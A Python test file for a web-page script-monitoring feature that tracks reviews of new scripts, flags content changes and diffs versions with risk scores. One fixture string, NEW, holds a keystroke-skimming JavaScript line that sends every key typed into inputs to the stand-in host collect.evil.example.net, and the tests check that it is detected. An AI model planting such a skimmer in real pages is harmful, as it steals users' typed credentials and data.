"""New scripts wait for a review, and a change can be looked at before it is approved."""

import time

import pytest
from app.models.models import PageProtectAssetContent, PageProtectScript, PageProtectScriptAnalysis
from app.services import page_protect_hasher as hasher
from app.services import page_protect_review as review
from app.services.page_protect import get_stats
from app.services.page_protect_analysis import content_hash
from app.services.page_protect_grouping import consolidate_scripts, upsert_inventory
from app.services.page_protect_hasher import FetchResult
from tests.factories import make_page_protect_script

OLD = "function track(){\n  send('page');\n}\ntrack();\n"
NEW = (
    "function track(){\n  send('page');\n}\ntrack();\n"
    "document.querySelectorAll('input').forEach(i=>i.addEventListener('keydown',e=>"
    "fetch('https://collect.evil.example.net/x',{method:'POST',body:e.key})));\n"
)


def _store(db, content_hash, content):
    db.add(PageProtectAssetContent(hash=content_hash, content=content, size=len(content), source="server"))
    db.flush()


@pytest.mark.parametrize(("kind", "status"), [("script", "new"), ("frame", "new"), ("img", None), ("style", None)])
def test_only_what_runs_code_has_to_be_reviewed(db, kind, status):
    row = upsert_inventory(db, f"https://cdn.example.com/{kind}", kind, "cdn.example.com", "beacon")
    assert row.review_status == status


def test_new_scripts_are_counted_until_approved(db):
    row = upsert_inventory(db, "https://cdn.example.com/a.js", "script", "cdn.example.com", "beacon")
    make_page_protect_script(db, url="https://cdn.example.com/old.js")  # from before there were reviews
    assert get_stats(db)["new_scripts"] == 1
    review.approve(db, row, approved_by="ana", note="  Chat widget, ticket 12 ")
    assert (row.review_status, row.reviewed_by, row.notes) == ("approved", "ana", "Chat widget, ticket 12")
    assert row.reviewed_at is not None
    assert get_stats(db)["new_scripts"] == 0


def test_seen_again_stays_approved(db):
    row = upsert_inventory(db, "https://cdn.example.com/a.js", "script", "cdn.example.com", "beacon")
    review.approve(db, row, approved_by="ana")
    again = upsert_inventory(db, "https://cdn.example.com/a.js", "script", "cdn.example.com", "beacon")
    assert again.id == row.id
    assert again.review_status == "approved"


def test_approving_a_change_makes_it_the_known_content(db):
    row = make_page_protect_script(db, last_hash="new", hash_changed=True, notes="keep me")
    row.first_hash = row.previous_hash = "old"
    review.approve(db, row, approved_by="ana", expected_hash="new")
    assert (row.first_hash, row.last_hash, row.hash_changed, row.previous_hash) == ("new", "new", False, None)
    assert row.notes == "keep me"


@pytest.mark.parametrize("seen", [{"expected_hash": "seen"}, {"expected_client_hash": "seen"}])
def test_content_that_changed_again_is_not_approved_unseen(db, seen):
    row = make_page_protect_script(db, last_hash="newer", hash_changed=True)
    with pytest.raises(review.ContentChanged):
        review.approve(db, row, approved_by="ana", **seen)
    assert row.hash_changed is True
    assert row.review_status is None


def test_other_content_in_browsers_has_to_be_approved_by_its_own_hash(db):
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.client_hash, row.client_hash_mismatch = "client", True
    review.approve(db, row, approved_by="ana", expected_hash="new")
    assert (row.hash_changed, row.client_hash_mismatch) == (False, True)
    review.approve(db, row, approved_by="ana", expected_hash="new", expected_client_hash="client")
    assert row.client_hash_mismatch is False


def _serve(monkeypatch, text):
    import hashlib

    body = text.encode()
    result = FetchResult(hash=hashlib.sha256(body).hexdigest(), content=text, size=len(body), content_type="text/javascript")
    monkeypatch.setattr(hasher, "hash_script", lambda script: result)
    return result.hash


def test_a_change_keeps_the_hash_from_before_it_was_flagged(db, monkeypatch):
    row = make_page_protect_script(db)
    first = _serve(monkeypatch, "1")
    hasher.check_script(db, row)
    for text in ("2", "3"):
        last = _serve(monkeypatch, text)
        hasher.check_script(db, row)
    assert (row.hash_changed, row.previous_hash, row.last_hash) == (True, first, last)


def test_what_changed(db):
    _store(db, "old", OLD)
    _store(db, "new", NEW)
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.previous_hash = "old"
    result = review.compare(db, row)
    assert result["kind"] == "changed"
    assert result["before"]["available"] and result["after"]["available"]
    assert result["after"]["risk_score"] > result["before"]["risk_score"]
    assert result["behaviors_added"]
    assert "third_party_endpoints" not in {b["id"] for b in result["behaviors_added"]}
    assert result["behaviors_removed"] == []
    assert result["hosts_added"] == ["collect.evil.example.net"]
    assert result["hosts_removed"] == []
    assert {line["type"] for line in result["lines"]} == {"same", "added"}
    assert any("keydown" in line["text"] for line in result["lines"] if line["type"] == "added")


def test_a_version_has_the_same_score_as_in_the_inventory(db):
    _store(db, "old", OLD)
    _store(db, "new", NEW)
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.previous_hash = "old"

    def scores():
        result = review.compare(db, row)
        return result["before"]["risk_score"], result["after"]["risk_score"]

    def analyzed(text, score):
        db.add(
            PageProtectScriptAnalysis(
                script_id=row.id, content_hash=content_hash(text), status="done", risk_score=score, risk_level="low"
            )
        )
        db.flush()

    code_alone = scores()
    # One side only would compare two ways of rating rather than two versions.
    analyzed(OLD, 33)
    assert scores() == code_alone
    analyzed(NEW, 99)
    assert scores() == (33, 99)


def test_what_browsers_get_is_compared_with_what_the_server_gets(db):
    _store(db, "server", OLD)
    _store(db, "client", NEW)
    row = make_page_protect_script(db, last_hash="server")
    row.client_hash, row.client_hash_mismatch = "client", True
    result = review.compare(db, row)
    assert (result["kind"], result["before"]["hash"], result["after"]["hash"]) == ("mismatch", "server", "client")
    assert result["hosts_added"] == ["collect.evil.example.net"]


def test_a_version_that_was_not_stored_is_named(db):
    _store(db, "new", NEW)
    row = make_page_protect_script(db, last_hash="new", hash_changed=True)
    row.first_hash = "gone"
    result = review.compare(db, row)
    assert (result["before"]["available"], result["after"]["available"]) == (False, True)
    assert result["after"]["risk_score"] is not None
    assert result["lines"] == []
    assert result["behaviors_added"] == []


def test_minified_code_is_compared_by_statement():
    code = ";".join(f"var a{n}={n}" for n in range(500))
    lines, truncated = review.diff_lines(code, code.replace("a250=250", "a250=eval(x)"))
    assert not truncated
    assert [line for line in lines if line["type"] != "same"] == [
        {"type": "removed", "text": "var a250=250;"},
        {"type": "added", "text": "var a250=eval(x);"},
    ]
    assert len(lines) == 2 + 2 * review.CONTEXT_LINES


@pytest.mark.parametrize("line", ["var x{n}={n};", "}}", "x"])
def test_large_rewrites_are_bounded(line):
    before = "\n".join(line.replace("{n}", str(n)) for n in range(60_000))
    after = "\n".join((line + "/*b*/").replace("{n}", str(n + 7)) for n in range(60_000))
    start = time.monotonic()
    lines, truncated = review.diff_lines(before, after)
    assert time.monotonic() - start < 10
    assert truncated
    assert len(lines) == review.MAX_DIFF_LINES


def test_repetitive_code_just_below_the_limit_is_fast():
    size = int(review.MAX_EXACT_CELLS**0.5)
    before = "\n".join("ab"[n % 2] for n in range(size))
    after = "\n".join("ba"[(n // 3) % 2] for n in range(size))
    start = time.monotonic()
    review.diff_lines(before, after)
    assert time.monotonic() - start < 10


def test_merging_does_not_hide_a_script_that_waits_for_its_review(db):
    known = make_page_protect_script(db, url="https://cdn.example.com/app.js?v=1")
    known.review_status, known.reviewed_by = "approved", "ana"
    new = make_page_protect_script(db, url="https://cdn.example.com/app.js?v=2")
    new.review_status = "new"
    known.url_key = new.url_key = None
    db.commit()
    consolidate_scripts(db, dry_run=False)
    row = db.query(PageProtectScript).one()
    assert (row.review_status, row.reviewed_by) == ("new", None)
